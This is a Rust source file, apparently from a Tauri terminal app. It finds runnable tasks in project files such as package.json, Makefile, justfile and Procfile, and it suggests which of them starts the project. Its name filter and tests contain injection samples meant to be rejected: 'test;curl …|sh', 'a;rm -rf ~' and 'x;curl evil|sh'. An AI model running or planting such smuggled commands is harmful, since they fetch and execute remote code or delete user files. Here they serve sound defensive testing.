//! Finds the commands a project already declares (npm scripts, Composer scripts,
//! Compose services, Make targets, just recipes, Procfile entries…) and suggests
//! which of them start the project. Nothing here runs a command: the terminal does,
//! typed into the user's own shell, so whatever their shell can run works.

use serde::{Deserialize, Serialize};
use std::path::Path;

#[derive(Serialize, Deserialize, Clone, PartialEq, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Task {
    /// Short label, used as the tab name: `dev`, `test`, `compose up`.
    pub name: String,
    /// What gets typed into the shell.
    pub command: String,
    /// The file the task came from, such as `package.json`. Empty for tasks the user wrote.
    #[serde(default)]
    pub source: String,
}

#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ProjectTasks {
    /// Every task found, in file order, grouped by source.
    pub tasks: Vec<Task>,
    /// The tasks that most likely start the project, for when the user hasn't set a run recipe.
    pub suggested: Vec<Task>,
}

/// Script names that usually start a development server or watcher, best first.
const START_NAMES: &[&str] = &["dev", "start", "serve", "develop", "watch", "run", "up"];

/// Whether a name from a project file can go into a shell command as is. A name like
/// `test;curl …|sh` would run a second command, so such names are left out.
fn plain_name(name: &str) -> bool {
    !name.is_empty() && name.chars().all(|c| c.is_alphanumeric() || "_:.@/+-".contains(c))
}

fn task(name: impl Into<String>, command: impl Into<String>, source: &str) -> Task {
    Task { name: name.into(), command: command.into(), source: source.into() }
}

/// Reads a project file only if it is a regular file of a sane size: anything else
/// named `package.json` or `Makefile` (a FIFO, a device) could block the read forever.
fn read_text(path: &Path) -> Option<String> {
    const MAX: u64 = 1024 * 1024;
    let meta = std::fs::metadata(path).ok()?;
    if !meta.is_file() || meta.len() > MAX {
        return None;
    }
    std::fs::read_to_string(path).ok()
}

fn read_json(path: &Path) -> Option<serde_json::Value> {
    serde_json::from_str(&read_text(path)?).ok()
}

/// Keys of a JSON object field, in file order.
fn object_keys(value: &serde_json::Value, field: &str) -> Vec<String> {
    value.get(field).and_then(|v| v.as_object()).map(|o| o.keys().cloned().collect()).unwrap_or_default()
}

/// How a Node project runs its scripts, told by its lockfile.
fn node_runner(dir: &Path) -> &'static str {
    if dir.join("bun.lockb").exists() || dir.join("bun.lock").exists() {
        "bun run"
    } else if dir.join("pnpm-lock.yaml").exists() {
        "pnpm"
    } else if dir.join("yarn.lock").exists() {
        "yarn"
    } else {
        "npm run"
    }
}

/// Scripts npm runs by itself around install, pack and publish.
const NPM_LIFECYCLE: &[&str] = &[
    "install", "preinstall", "postinstall", "prepare", "prepublish", "prepublishOnly",
    "prepack", "postpack", "publish", "postpublish", "dependencies",
];

fn node(dir: &Path, out: &mut Vec<Task>) {
    let Some(pkg) = read_json(&dir.join("package.json")) else { return };
    let run = node_runner(dir);
    let scripts = object_keys(&pkg, "scripts");
    // A Tauri app's `tauri` script is the CLI itself; `dev` only starts the web half.
    if scripts.iter().any(|s| s == "tauri") {
        out.push(task("tauri dev", format!("{run} tauri dev"), "package.json"));
    }
    for name in &scripts {
        // Hooks run on their own: lifecycle scripts, and `pre<x>`/`post<x>` around a script
        // `<x>`. Names that only start that way, such as `preview` or `postcss`, are kept.
        let hook = |prefix: &str| name.strip_prefix(prefix).is_some_and(|base| scripts.iter().any(|s| s == base));
        if NPM_LIFECYCLE.contains(&name.as_str()) || hook("pre") || hook("post") || !plain_name(name) {
            continue;
        }
        out.push(task(name, format!("{run} {name}"), "package.json"));
    }
}

fn deno(dir: &Path, out: &mut Vec<Task>) {
    for file in ["deno.json", "deno.jsonc"] {
        if let Some(cfg) = read_json(&dir.join(file)) {
            for name in object_keys(&cfg, "tasks") {
                if plain_name(&name) {
                out.push(task(&name, format!("deno task {name}"), file));
            }
            }
            return;
        }
    }
}

fn composer(dir: &Path, out: &mut Vec<Task>) {
    if let Some(cfg) = read_json(&dir.join("composer.json")) {
        for name in object_keys(&cfg, "scripts") {
            // Composer fires these on its own events (install, update, autoload dump).
            if name.starts_with("pre-") || name.starts_with("post-") {
                continue;
            }
            if plain_name(&name) { out.push(task(&name, format!("composer run {name}"), "composer.json")); }
        }
    }
    if dir.join("artisan").exists() {
        out.push(task("serve", "php artisan serve", "artisan"));
    }
}

/// Compose file names, in the order Docker Compose itself looks for them.
const COMPOSE_FILES: &[&str] = &["compose.yaml", "compose.yml", "docker-compose.yaml", "docker-compose.yml"];

fn compose(dir: &Path, out: &mut Vec<Task>) {
    if let Some(file) = COMPOSE_FILES.iter().find(|f| dir.join(f).exists()) {
        out.push(task("compose up", "docker compose up", file));
        out.push(task("compose down", "docker compose down", file));
    }
}

/// Targets of a Makefile: lines like `name:` or `name: deps`, skipping special
/// targets (`.PHONY`), pattern rules (`%.o:`) and variable assignments (`X := y`).
fn make(dir: &Path, out: &mut Vec<Task>) {
    let Some(text) = ["Makefile", "makefile", "GNUmakefile"].iter().find_map(|f| read_text(&dir.join(f)))
    else {
        return;
    };
    let mut seen = Vec::new();
    for line in text.lines() {
        if line.starts_with(|c: char| c.is_whitespace() || c == '.' || c == '#') {
            continue;
        }
        let Some((head, rest)) = line.split_once(':') else { continue };
        if rest.starts_with('=') || head.contains(['=', '%', '$', ' ']) || head.is_empty() {
            continue;
        }
        if !seen.contains(&head) {
            seen.push(head);
            if plain_name(&head) { out.push(task(head, format!("make {head}"), "Makefile")); }
        }
    }
}

/// Recipes of a justfile: `name:` or `name arg:` at the start of a line, skipping
/// settings and assignments (`set x := y`, `x := y`) and private `_helpers`.
fn just(dir: &Path, out: &mut Vec<Task>) {
    let Some(text) = ["justfile", "Justfile", ".justfile"].iter().find_map(|f| read_text(&dir.join(f)))
    else {
        return;
    };
    for line in text.lines() {
        if line.starts_with(|c: char| c.is_whitespace() || c == '#' || c == '_' || c == '[' || c == '@') {
            continue;
        }
        let Some((head, rest)) = line.split_once(':') else { continue };
        if rest.starts_with('=') || head.starts_with("set ") || head.starts_with("alias ") || head.starts_with("import ") {
            continue;
        }
        if let Some(name) = head.split_whitespace().next() {
            if plain_name(&name) { out.push(task(name, format!("just {name}"), "justfile")); }
        }
    }
}

/// `Procfile.dev` (Rails, Foreman, Overmind) is the development one; `Procfile` is often production.
fn procfile(dir: &Path, out: &mut Vec<Task>) {
    for file in ["Procfile.dev", "Procfile"] {
        let Some(text) = read_text(&dir.join(file)) else { continue };
        for line in text.lines() {
            if let Some((name, cmd)) = line.split_once(':') {
                let (name, cmd) = (name.trim(), cmd.trim());
                if !name.is_empty() && !name.starts_with('#') && !cmd.is_empty() {
                    out.push(task(name, cmd, file));
                }
            }
        }
        return;
    }
}

fn languages(dir: &Path, out: &mut Vec<Task>) {
    if dir.join("Cargo.toml").exists() {
        out.push(task("run", "cargo run", "Cargo.toml"));
        out.push(task("test", "cargo test", "Cargo.toml"));
    }
    if dir.join("go.mod").exists() {
        out.push(task("run", "go run .", "go.mod"));
        out.push(task("test", "go test ./...", "go.mod"));
    }
    if dir.join("manage.py").exists() {
        out.push(task("runserver", "python manage.py runserver", "manage.py"));
    }
    if dir.join("bin/dev").exists() {
        out.push(task("dev", "bin/dev", "bin/dev"));
    } else if dir.join("bin/rails").exists() {
        out.push(task("server", "bin/rails server", "bin/rails"));
    }
    // PowerShell, like a Unix shell, runs nothing from the current folder without `.\\`.
    let gradle = if cfg!(windows) { ".\\gradlew.bat" } else { "./gradlew" };
    if dir.join("gradlew").exists() {
        out.push(task("run", format!("{gradle} run"), "gradlew"));
        out.push(task("test", format!("{gradle} test"), "gradlew"));
    }
    let maven = if cfg!(windows) { ".\\mvnw.cmd" } else { "./mvnw" };
    if dir.join("mvnw").exists() {
        out.push(task("test", format!("{maven} test"), "mvnw"));
    }
}

/// What starts a project when its user hasn't said, from what it declares:
/// the Compose stack if there is one, then the start command of the main tool.
fn suggest(tasks: &[Task]) -> Vec<Task> {
    const ARTISAN: &str = "php artisan serve";
    let mut out = Vec::new();
    let compose_up = tasks.iter().find(|t| t.command == "docker compose up");
    out.extend(compose_up.cloned());

    // A dev Procfile lists every process the app needs, so it is the whole answer.
    let procs: Vec<Task> = tasks.iter().filter(|t| t.source == "Procfile.dev").cloned().collect();
    if !procs.is_empty() {
        out.extend(procs);
        return out;
    }

    // These are the documented way to start their stacks, so they win over script names.
    const CANONICAL: &[&str] = &["bin/dev", "bin/rails server", "python manage.py runserver"];
    let start = tasks
        .iter()
        .find(|t| CANONICAL.contains(&t.command.as_str()) || t.name == "tauri dev")
        .or_else(|| {
        START_NAMES.iter().find_map(|name| {
            tasks.iter().find(|t| t.name == *name && t.command != "docker compose up" && t.command != ARTISAN)
        })
    });

    // Laravel: containers already serve the app; without them `artisan serve` does,
    // unless a Composer `dev` script (which starts the server itself) was picked.
    let serves_itself = start.is_some_and(|t| t.source == "composer.json");
    if compose_up.is_none() && !serves_itself {
        out.extend(tasks.iter().find(|t| t.command == ARTISAN).cloned());
    }
    out.extend(start.cloned());
    out
}

pub fn detect(dir: &Path) -> ProjectTasks {
    let mut tasks = Vec::new();
    // Containers first: when a project has them, they are what starts it.
    compose(dir, &mut tasks);
    node(dir, &mut tasks);
    deno(dir, &mut tasks);
    composer(dir, &mut tasks);
    make(dir, &mut tasks);
    just(dir, &mut tasks);
    procfile(dir, &mut tasks);
    languages(dir, &mut tasks);
    let suggested = suggest(&tasks);
    ProjectTasks { tasks, suggested }
}

#[tauri::command]
pub async fn project_tasks(path: String) -> ProjectTasks {
    tauri::async_runtime::spawn_blocking(move || detect(Path::new(&path)))
        .await
        .unwrap_or_else(|_| ProjectTasks { tasks: Vec::new(), suggested: Vec::new() })
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    /// A FIFO named like a project file must not hang task detection.
    #[cfg(unix)]
    #[test]
    fn a_fifo_named_package_json_is_skipped() {
        let dir = tempdir::Dir::new();
        let fifo = dir.0.join("package.json");
        let made = std::process::Command::new("mkfifo").arg(&fifo).status().unwrap().success();
        assert!(made);
        let (tx, rx) = std::sync::mpsc::channel();
        let path = dir.0.clone();
        std::thread::spawn(move || tx.send(detect(&path).tasks.len()).unwrap());
        assert_eq!(rx.recv_timeout(std::time::Duration::from_secs(3)), Ok(0));
    }

    fn project(files: &[(&str, &str)]) -> tempdir::Dir {
        let dir = tempdir::Dir::new();
        for (name, body) in files {
            let path = dir.0.join(name);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, body).unwrap();
        }
        dir
    }

    fn commands(tasks: &[Task]) -> Vec<&str> {
        tasks.iter().map(|t| t.command.as_str()).collect()
    }

    #[test]
    fn node_scripts_use_the_lockfile_package_manager() {
        let dir = project(&[
            ("package.json", r#"{"scripts":{"predev":"x","dev":"vite","test":"vitest"}}"#),
            ("pnpm-lock.yaml", ""),
        ]);
        let found = detect(&dir.0);
        assert_eq!(commands(&found.tasks), ["pnpm dev", "pnpm test"]);
        assert_eq!(commands(&found.suggested), ["pnpm dev"]);
    }

    #[test]
    fn node_hooks_are_skipped_but_lookalikes_are_kept() {
        let dir = project(&[(
            "package.json",
            r#"{"scripts":{"prebuild":"x","build":"vite build","preview":"vite preview","postcss":"x","postinstall":"x","a;rm -rf ~":"x"}}"#,
        )]);
        assert_eq!(commands(&detect(&dir.0).tasks), ["npm run build", "npm run preview", "npm run postcss"]);
    }

    #[test]
    fn makefile_targets_that_are_not_plain_names_are_left_out() {
        let dir = project(&[("Makefile", "test:\n\tgo test\nx;curl evil|sh:\n\techo\n")]);
        assert_eq!(commands(&detect(&dir.0).tasks), ["make test"]);
    }

    #[test]
    fn compose_comes_first_then_the_dev_script() {
        let dir = project(&[
            ("docker-compose.yml", "services: {}"),
            ("composer.json", r#"{"scripts":{"post-autoload-dump":"x","test":"pest"}}"#),
            ("package.json", r#"{"scripts":{"watch":"mix watch"}}"#),
            ("artisan", ""),
        ]);
        let found = detect(&dir.0);
        assert_eq!(commands(&found.suggested), ["docker compose up", "npm run watch"]);
        assert!(commands(&found.tasks).contains(&"composer run test"));
        assert!(!commands(&found.tasks).iter().any(|c| c.contains("post-autoload")));
    }

    #[test]
    fn laravel_without_compose_serves_with_artisan() {
        let dir = project(&[("composer.json", "{}"), ("artisan", "")]);
        assert_eq!(commands(&detect(&dir.0).suggested), ["php artisan serve"]);
        let vite = project(&[("composer.json", "{}"), ("artisan", ""), ("package.json", r#"{"scripts":{"dev":"vite"}}"#)]);
        assert_eq!(commands(&detect(&vite.0).suggested), ["php artisan serve", "npm run dev"]);
        let composer_dev = project(&[("composer.json", r#"{"scripts":{"dev":"concurrently ..."}}"#), ("artisan", "")]);
        assert_eq!(commands(&detect(&composer_dev.0).suggested), ["composer run dev"]);
    }

    #[test]
    fn procfile_dev_lists_every_process() {
        let dir = project(&[("Procfile.dev", "web: bin/rails server\ncss: bin/rails tailwindcss:watch\n")]);
        assert_eq!(commands(&detect(&dir.0).suggested), ["bin/rails server", "bin/rails tailwindcss:watch"]);
    }

    #[test]
    fn makefile_targets_skip_specials_and_variables() {
        let dir = project(&[("Makefile", ".PHONY: dev\nCC := gcc\ndev: deps\n\tgo run .\n%.o: %.c\n\ttest:\ntest:\n")]);
        assert_eq!(commands(&detect(&dir.0).tasks), ["make dev", "make test"]);
    }

    #[test]
    fn justfile_recipes_skip_settings_and_private_ones() {
        let dir = project(&[("justfile", "set shell := [\"bash\"]\nport := \"3000\"\nserve host='x':\n  echo\n_helper:\n  echo\n")]);
        assert_eq!(commands(&detect(&dir.0).tasks), ["just serve"]);
    }

    #[test]
    fn tauri_apps_run_the_tauri_cli() {
        let dir = project(&[("package.json", r#"{"scripts":{"dev":"vite","tauri":"tauri"}}"#)]);
        assert_eq!(commands(&detect(&dir.0).suggested), ["npm run tauri dev"]);
    }

    #[test]
    fn empty_folder_has_nothing_to_run() {
        let dir = project(&[]);
        let found = detect(&dir.0);
        assert!(found.tasks.is_empty() && found.suggested.is_empty());
    }

    /// A throwaway folder under the system temp dir, removed when dropped.
    mod tempdir {
        pub struct Dir(pub std::path::PathBuf);
        impl Dir {
            pub fn new() -> Self {
                use std::sync::atomic::{AtomicU32, Ordering};
                static N: AtomicU32 = AtomicU32::new(0);
                let name = format!("almirante-tasks-{}-{}", std::process::id(), N.fetch_add(1, Ordering::Relaxed));
                let path = std::env::temp_dir().join(name);
                std::fs::create_dir_all(&path).unwrap();
                Dir(path)
            }
        }
        impl Drop for Dir {
            fn drop(&mut self) {
                let _ = std::fs::remove_dir_all(&self.0);
            }
        }
    }
}
